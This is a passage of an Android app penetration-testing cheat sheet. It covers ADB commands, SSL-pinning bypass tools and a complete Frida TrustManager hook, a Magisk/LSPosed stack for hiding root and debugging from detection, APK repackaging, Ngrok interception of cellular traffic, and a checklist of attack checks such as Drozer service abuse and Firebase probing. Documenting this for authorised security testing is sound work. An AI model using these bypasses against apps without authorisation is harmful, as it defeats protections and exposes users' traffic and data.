# activity manager
adb shell dumpsys activity services | grep com.vulnapp
adb shell am startservice -n com.vulnapp/.SensitiveService
adb shell am startservice -n com.vulnapp/.DataSyncService --es "sync" "malicious_data"
```

---

## ADB Commands
```bash
adb devices                                      # list emulators
adb -s 127.0.0.1:6555 shell
adb -s 127.0.0.1:6555 pull path/to/file.ext ./
adb root
adb logcat [options] [filter]
adb kill-server / adb start-server / adb reboot
adb shell install <apk> | install -r <path> | uninstall <name>
adb get-state / adb get-serialno
adb shell dumpsys iphonesybinfo                  # IMEI
adb shell netstat                                # TCP connectivity
adb shell dumpsys battery
adb shell pm list features
adb shell service list
adb shell dumpsys activity <package>/<activity>
adb shell ps
adb shell wm size                                # screen resolution
dumpsys window windows | grep -E 'mCurrentFocus|mFocusedApp'   # current activity
adb bugreport
```

---

## SSL Pinning Bypass

### Frameworks / tools
- **Xposed** modules (no APK mod / ROM flash): `TrustMeAlready`, `JustTrustMe`, `SSLUnpinning_Xposed`.
- **Frida**: extract `frida-server` binary → push via ADB → run as background process → use prebuilt or custom hook scripts. Codeshare: `frida -U --codeshare akabe1/frida-multiple-unpinning -f YOUR_BINARY`.
- **Objection** (Frida wrapper, auto-patches APK):
```
objection patchapk -s package.apk
objection explore --startup-command 'android sslpinning disable'
android sslpinning disable
```
- Other: Frida Gadget (manual/auto patch), APKLAB / APKLab static patch, Android SSL TrustKiller, Inspeckage.

### Flutter apps (pinning lives in native libflutter, not Java)
- **ProxyDroid** for global traffic routing.
- **reFlutter** tool.
- NVISO "Disable TLS Verification" Frida scripts targeting Flutter TLS verify.
- Direct edit of `main.dart` to disable cert validation + set proxy.

### Frida X509TrustManager bypass (full)
```javascript
Java.perform(function() {
    var X509TrustManager = Java.use("javax.net.ssl.X509TrustManager");
    var TrustManager = Java.registerClass({
        name: "com.example.FakeTrustManager",
        implements: [X509TrustManager],
        methods: {
            checkClientTrusted: function(chain, authType) {},
            checkServerTrusted: function(chain, authType) {},
            getAcceptedIssuers: function() { return []; }
        }
    });
    var SSLContext = Java.use("javax.net.ssl.SSLContext");
    var context = SSLContext.getInstance("TLS");
    context.init(null, [TrustManager.$new()], null);
});
```
- **Gotcha**: if ineffective, hook `OkHttpClient$Builder` directly.

---

## Magisk & LSPosed Modules (RASP / detection bypass stack)
- **Zygisk** — enable in Magisk → Settings → reboot; verify `adb shell su -c magisk --zygisk`. Required by most LSPosed modules.
- **Shamiko** (Zygisk) — hides root; disable "Enforce DenyList" in Magisk, configure hidden apps. Modern replacement for **Magisk Hide** (legacy).
- **"Always Trust User Certificates"** (LSPosed) — forces apps to trust user CA store → defeats pinning for Burp/Charles. Combine with `adb shell settings put global http_proxy ...` or VPN.
- **Hide Debugging** (LSPosed) — defeats anti-debug (JDWP/Frida/Xposed).
- **Hide My App List** (LSPosed) — hides Frida/Burp/cheat packages from target's view (RASP bypass).
- **I Am Not Developer** (LSPosed) — returns false for developer-options flags.
- **NoHello** (LSPosed) — blocks startup handshake/checks.

### Workflow (hardened app)
1. Root w/ Magisk + Zygisk → 2. Shamiko (hide root) → 3. Hide My App List (hide tools) → 4. Hide Debugging → 5. SSL Pinning bypass → 6. I Am Not Developer.

---

## Signing / Rebuilding APKs
```bash
apktool d <apk>            # -r to skip resources if errors
apktool b game_test/       # rebuild (pass DIR not apk) -> dist/
keytool -genkey -v -keystore ~/android-app-hack.keystore -alias alias_name -keyalg RSA -keysize 2048 -validity 365
zipalign 4 app-debug.apk outfile.apk          # MUST align (4-byte) before signing
apksigner sign --ks ~/android-app-hack.keystore new-debug.apk
adb install -r new-debug.apk
```
- Android 11/12 newer flow uses same chain via `java -jar apktool_2.5.0.jar d|b`.

---

## Getting the Target APK
```bash
adb shell pm list packages | grep "AppName"
adb shell pm path packageName
adb pull <pathToApk>
```
- Other sources: program-provided (Google Drive/self-host), **APK Extractor** app, **APK Downloader** Chrome ext, online (`apkgk.com`, `apps.evozi.com`), **Aurora Store**, **Aurora CLI** (keygenqt), **`EFForg/apkeep`**.

---

## Intercepting Cellular Traffic via Mobile Data + Ngrok
Problem: on cellular, device and Burp are on different networks → local proxy unreachable. Bridge with an internet tunnel.

1. **Burp** proxy listener active on `127.0.0.1:8080`.
2. **Ngrok** TCP tunnel:
```bash
ngrok config add-authtoken <token>
ngrok tcp 8080           # -> public endpoint e.g. 0.tcp.ngrok.io:12345
```
3. On device install proxy-manager app (**Super Proxy**); create profile → HTTP Host = `0.tcp.ngrok.io`, Port = `12345`; activate on cellular.
4. HTTPS inspection: browse `http://burp` on device → install Burp CA as trusted root cert.
5. Verify: generate device traffic → check Burp HTTP History.
- **Internal/sensitive alt**: self-hosted tunnel, or private VPN via OpenVPN/WireGuard.

---

## APK Pentesting Checklist (master)

### 1. SSL Pinning bypass
- [ ] Objection: `android sslpinning disable`
- [ ] Frida: `frida -U --codeshare akabe1/frida-multiple-unpinning -f YOUR_BINARY`
- [ ] Xposed: TrustMeAlready / SSLUnpinning module
- [ ] APKLab static patch
- [ ] Check if code manipulation possible

### 2. Root Detection bypass
- [ ] MagiskHide (≤ v23.0) / Zygisk DenyList (> v23.0)
- [ ] Tamper smali; patch out checks / NOP
- [ ] Frida: `https://codeshare.frida.re/@dzonerzy/fridantiroot/`
- [ ] Medusa `helpers/anti_debug` module
- [ ] Objection method:
```
dex2jar the apk → identify root-detection library
objection -g com.test.app explore
android hooking list class_methods <root detection class>
android hooking set return_value <root_detect_class.method> false
```
- [ ] Trick: if prompt persists, press **back** (don't kill app), reopen → prompt gone.
- [ ] Rename `su` binary; unmount `/proc`; hook Java/native APIs; kernel-module hooks.

### 3. Emulator Detection bypass
- [ ] Modify `build.prop`
- [ ] NOP-patch detection bytecode/native code
- [ ] Frida/Xposed hook filesystem APIs; return real-device values (e.g. override `TelephonyManager.getDeviceID` → real IMEI)

### 4. Sensitive Data in Logcat
```bash
adb logcat | grep "$(adb shell ps | grep <package-name> | awk '{print $2}')"
```
- [ ] Check for unencrypted requests/data + sensitive values in logs.

### 5. Sensitive Data in Local Storage
- [ ] Internal + external storage for app-created files with sensitive data.
- [ ] Dev/backup/old files in production build.
- [ ] SQLite at `/data/data/<pkg>/databases` — content + encryption; if encrypted, how is key generated/stored (see OWASP Keystore "Storing a Key").
- [ ] Shared Prefs XML `/data/data/<pkg>/shared_prefs` — insecure/unencrypted by default (secure-preferences may encrypt).
- [ ] File perms in `/data/data/<pkg>` — only app user/group (e.g. `u0_a82`) should have `rwx`.
- [ ] **Ghost Files in Shared Preferences**: with WRITE (not overwrite) on `shared_prefs`, create a `.bak` yourself → on next load Android silently renames `.bak` over the real settings.
- [ ] Firebase RTDB misconfig: `https://<firebaseProjectName>.firebaseio.com/.json`
- [ ] Realm DB in `/data/data/<pkg>/files/` (default `default.realm`, often unencrypted) — inspect with Realm Browser.

### 6. Sensitive Data in Memory
- [ ] Dump with `fridump.py`.

### 7. Weak Signer Certificate
- [ ] Weak algos like `SHA1withRSA`; **Janus** vulnerability; debug certificate.

### 8. Vulnerable Activities
- [ ] Auth bypass — protected activity reachable via ADB.
- [ ] Exported sensitive activity restriction.
- [ ] Task hijacking.
- [ ] DoS / crash via malformed intent.

### 9. WebView
- [ ] XSS, LFI, insecure `setJavaScriptEnabled(true)`, insecure `loadUrl()`, `addJavascriptInterface`/`setJavaScriptEnabled(true)` exposure.

### 10. Intent Filters / redirection
- [ ] Intent spoofing & sniffing (intent redirection = mobile OpenRedirect; data not filtered).

### 11. Broadcast Receivers
- [ ] Exported receivers lacking permissions.

### 12. Content Providers
- [ ] SQLi, path traversal, internal data access; if insert enabled → flood/lockdown DoS.

### 13. Obfuscation
- [ ] ProGuard / obfuscation present; sensitive code obfuscated.

### 14. Hardcoded Secrets
- [ ] Source for API keys, tokens, passwords, credentials.

### 15. Insecure Coding
- [ ] Insecure RNG, insecure functions, weak crypto (MD5, Base64 "encryption").

### 16. Insecure Deeplinks
- [ ] Explicit deeplinks with PendingIntent; implicit deeplinks to sensitive destinations; open redirect; local file disclosure; missing auth on sensitive actions.

### 17. Insecure Services (Drozer)
```bash
dz> run app.service.info -a com.mwr.example.sieve
run app.service.send com.mwr.example.sieve com.mwr.example.sieve.AuthService --msg 2354 9234 1 --extra string com.mwr.example.sieve.PIN 1337 --bundle-as-obj
adb shell dumpsys activity services | grep com.vulnapp
adb shell am startservice -n com.vulnapp/.SensitiveService
adb shell am startservice -n com.vulnapp/.DataSyncService --es "sync" "malicious_data"
```

### 18. Missing Integrity Checks
- [ ] Decompile → modify → recompile → still runs? (no tamper detection)

### 19. Insecure Android Permissions (manifest)
- [ ] Cleartext traffic enabled; debuggable=true; `dataExtractionRules` defined; backup mode enabled; unnecessary permissions.

### 20. Background Screen Caching
- [ ] Screenshot captured when app backgrounded (FLAG_SECURE missing).

### 21. Insecure Firebase
- [ ] Append `.json` to instance (read perms); replace `firebaseio.com` with `appspot.com/.json` (CORS).

### 22. Lock/Biometric Auth Bypass
- [ ] Bypass via runtime hooking / code modification.

### 23. Dynamic Analysis Key Checks
- [ ] API security tests, broken access control, server-side injection, sensitive data exposure, fuzzing.

### 24. Other
- [ ] Reused crypto keys; UI/screenshot data leaks; keyboard cache disabled; copy/paste disabled for sensitive fields; data masked on app switch; third-party keyboards disabled in sensitive fields.
